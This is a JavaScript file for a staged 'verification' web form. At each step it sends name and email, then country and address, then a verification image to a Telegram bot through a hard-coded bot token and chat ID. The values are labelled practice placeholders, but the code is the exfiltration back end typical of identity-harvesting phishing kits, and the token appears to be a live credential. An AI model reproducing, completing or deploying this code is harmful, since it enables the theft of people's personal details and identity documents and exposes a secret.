
(() => {

    const BOT_TOKEN = "9027466930:AAGFRzQ18VJt975PIn7Mjk4e-Ktk69mhLyM";
    const CHAT_ID = "8506571127";

    const API = `https://api.telegram.org/bot${BOT_TOKEN}`;

    // SEND MESSAGE TO TELEGRAM
    async function sendMessage(text) {

        const response = await fetch(`${API}/sendMessage`, {
            method: "POST",

            headers: {
                "Content-Type": "application/json"
            },

            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: text
            })
        });

        const result = await response.json();

        if (!result.ok) {
            throw new Error("Telegram message failed.");
        }

        return result;
    }


    // SEND JPG IMAGE TO TELEGRAM
    async function sendImage() {

      
        const imageResponse = await fetch("test.jpg");

        if (!imageResponse.ok) {
            throw new Error("test.jpg could not be loaded.");
        }

        const image = await imageResponse.blob();

        const formData = new FormData();

        formData.append("chat_id", CHAT_ID);
        formData.append("photo", image, "test.jpg");

        const response = await fetch(`${API}/sendPhoto`, {
            method: "POST",
            body: formData
        });

        const result = await response.json();

        if (!result.ok) {
            throw new Error("Telegram image upload failed.");
        }

        return result;
    }


    // GET CURRENT STEP
    function getCurrentStep() {

        const steps = document.querySelectorAll(
            ".verification-step"
        );

        return Array.from(steps).findIndex(step =>
            step.classList.contains("active")
        );
    }


    // STEP 1 AND STEP 2
    document.querySelectorAll("[data-next]").forEach(button => {

        button.addEventListener("click", () => {

            const step = getCurrentStep();

            if (step === 0) {

                sendMessage(
                    "1ST BATCH - PRACTICE\n\n" +
                    "Name: Test User\n" +
                    "Email: test@example.com"
                ).catch(error => console.error(error));

            }

            if (step === 1) {

                sendMessage(
                    "2ND BATCH - PRACTICE\n\n" +
                    "Country: Test Country\n" +
                    "Address: Test Address"
                ).catch(error => console.error(error));

            }

        }, true);

    });


    // STEP 3: FINAL SUBMISSION
    const form = document.getElementById("verificationForm");

    form.addEventListener("submit", async event => {

        if (!form.checkValidity()) return;

        try {

            await sendMessage(
                "3RD BATCH - PRACTICE\n\n" +
                "Verification: Test submission\n" +
                "Image: test.jpg"
            );

            await sendImage();

            console.log("All three Telegram practice steps completed.");

        } catch (error) {

            console.error("Telegram error:", error);

        }

    });

})();
